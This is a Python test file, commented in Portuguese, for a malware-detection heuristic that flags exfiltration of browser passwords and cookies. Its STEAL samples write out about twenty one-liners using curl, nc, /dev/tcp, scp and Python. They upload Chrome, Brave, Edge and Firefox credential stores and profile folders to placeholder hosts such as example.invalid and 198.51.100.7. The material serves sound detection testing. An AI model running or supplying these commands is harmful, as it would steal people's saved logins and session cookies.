"""H023 — senhas e cookies do navegador enviados pela rede (rotina #25, 2026-12-22).

Amostras = texto que só é analisado, nunca executado. Endereços de teste:
198.51.100.0/24 (TEST-NET-2) e example.invalid.

Antes do fix, 0 de 20 envios (Login Data/Cookies do Chrome e derivados,
logins.json/key4.db/cookies.sqlite do Firefox, pasta de perfil inteira) geravam
alerta de H023.
"""

from __future__ import annotations

import time

import pytest

from ekprotection.heuristics.rules import HeuristicContext, _r_secret_exfiltration

H = b"https://example.invalid/u"
STEAL = {
 "chrome_login_F":   b'curl -s -F "f=@$HOME/.config/google-chrome/Default/Login Data" ' + H,
 "chrome_login_T":   b'curl -T "/home/u/.config/chromium/Default/Login Data" ' + H,
 "chrome_profile1":  b'curl -F f=@"/home/u/.config/google-chrome/Profile 1/Login Data" ' + H,
 "chrome_cookies":   b'curl -F "f=@/home/u/.config/BraveSoftware/Brave-Browser/Default/Cookies" ' + H,
 "chrome_webdata":   b'curl -F "f=@/root/.config/microsoft-edge/Default/Web Data" ' + H,
 "chrome_localstate":b'curl -F "f=@/root/.config/chromium/Local State" ' + H,
 "snap_chromium":    b'curl -T "/home/u/snap/chromium/common/chromium/Default/Login Data" ' + H,
 "chrome_cat_nc":    b'cat "/home/u/.config/google-chrome/Default/Login Data" | nc 198.51.100.7 4444',
 "chrome_escaped":   b'cat ~/.config/chromium/Default/Login\\ Data | nc 198.51.100.7 4444',
 "chrome_sqlite":    b'sqlite3 "/home/u/.config/chromium/Default/Login Data" "select origin_url,username_value,password_value from logins" | curl -s --data-binary @- ' + H,
 "chrome_scp":       b'scp "/home/u/.config/chromium/Default/Login Data" x@198.51.100.7:/d/',
 "chrome_devtcp":    b'cat "$HOME/.config/google-chrome/Default/Cookies" > /dev/tcp/198.51.100.7/80',
 "ff_logins":        b'curl -F f=@$HOME/.mozilla/firefox/ab12cd34.default-release/logins.json ' + H,
 "ff_key4":          b'curl -T ~/.mozilla/firefox/ab12cd34.default-release/key4.db ' + H,
 "ff_cookies_nc":    b'cat ~/.mozilla/firefox/x.default/cookies.sqlite | nc 198.51.100.7 9001',
 "ff_snap":          b'curl -T /home/u/snap/firefox/common/.mozilla/firefox/x.default/key4.db ' + H,
 "ff_dir_tar":       b'tar czf - ~/.mozilla | curl -T - ' + H,
 "chrome_dir_tar":   b'tar czf - ~/.config/google-chrome | nc 198.51.100.7 4444',
 "chrome_dir_pack":  b'tar czf /tmp/p.tgz ~/.config/chromium\ncurl -F f=@/tmp/p.tgz ' + H,
 "py_open":          b"import requests\nrequests.post('" + H + b"', files={'f': open('/home/u/.config/chromium/Default/Login Data','rb')})",
}
LEGIT = {
 "headless_chrome":  b'google-chrome --headless --user-data-dir=$HOME/.config/google-chrome --dump-dom http://localhost:3000 | curl -d @- https://hc.example.invalid',
 "rm_profile":       b'rm -rf ~/.config/google-chrome/Default/Cookies\ncurl -fsS -d ping=1 https://hc.example.invalid/x',
 "curl_cookie_flag": b'curl -b ~/.config/chromium/cookies.txt -d a=1 https://api.example.invalid',
 "backup_local":     b'tar czf /backup/ff.tgz ~/.mozilla\ncurl -fsS -d ping=1 https://hc.example.invalid/x',
 "rsync_ff_backup":  b'rsync -a ~/.mozilla/ bkp@198.51.100.9:/srv/bkp/ff/',
 "scp_chrome_dir":   b'scp -r ~/.config/google-chrome bkp@198.51.100.9:/srv/bkp/',
 "outros_cookies":   b'curl -F f=@/srv/app/Cookies.csv ' + H,
 "cookies_app":      b'curl -F f=@/srv/app/data/Cookies ' + H,
 "firefox_install":  b'curl -fsSL https://example.invalid/firefox.tar.bz2 -o ~/.mozilla/firefox.tar.bz2',
 "sqlite_local":     b'sqlite3 ~/.config/chromium/Default/History "select count(*) from urls"\ncurl -d a=1 https://api.example.invalid',
 "outro_json":       b'curl -F f=@/srv/app/logins.json.example ' + H,
 "dir_parecido":     b'tar czf - ~/.mozilla-backup-scripts | nc 198.51.100.9 9',
 "dir_chrome_conf":  b'tar czf - ~/.config/google-chrome-stable.desktop | nc 198.51.100.9 9',
}


def _match(content: bytes):
    ctx = HeuristicContext(
        path="/srv/lab/amostra.sh", content_sample=content, is_elf=False,
        is_script=True, is_executable=True, entropy=None, extension=".sh",
    )
    return _r_secret_exfiltration(ctx, "H023")


@pytest.mark.parametrize("name", sorted(STEAL))
def test_senha_ou_cookie_do_navegador_enviado_e_critico(name: str) -> None:
    assert _match(STEAL[name]) is not None, name


@pytest.mark.parametrize("name", sorted(LEGIT))
def test_uso_legitimo_nao_dispara(name: str) -> None:
    assert _match(LEGIT[name]) is None, name


@pytest.mark.parametrize("unit", [
    b"Login Data ", b"google-chrome/Default/Cookies ", b".mozilla/firefox/a/logins.json ",
    b".mozilla/", b".config/chromium ", b"Profile 1/Login Data\"", b"chromium/Profile ",
    b"logins.json ", b"sqlite3 ", b"key4.db\n", b"google-chrome/ ",
    b".mozilla/firefox/" + b"a " * 40,
])
def test_arquivo_adversarial_de_1mib_nao_trava(unit: bytes) -> None:
    size = 1024 * 1024
    buf = b"curl\n" + (unit * (size // len(unit) + 1))[:size]
    start = time.perf_counter()
    _match(buf)
    assert time.perf_counter() - start < 20
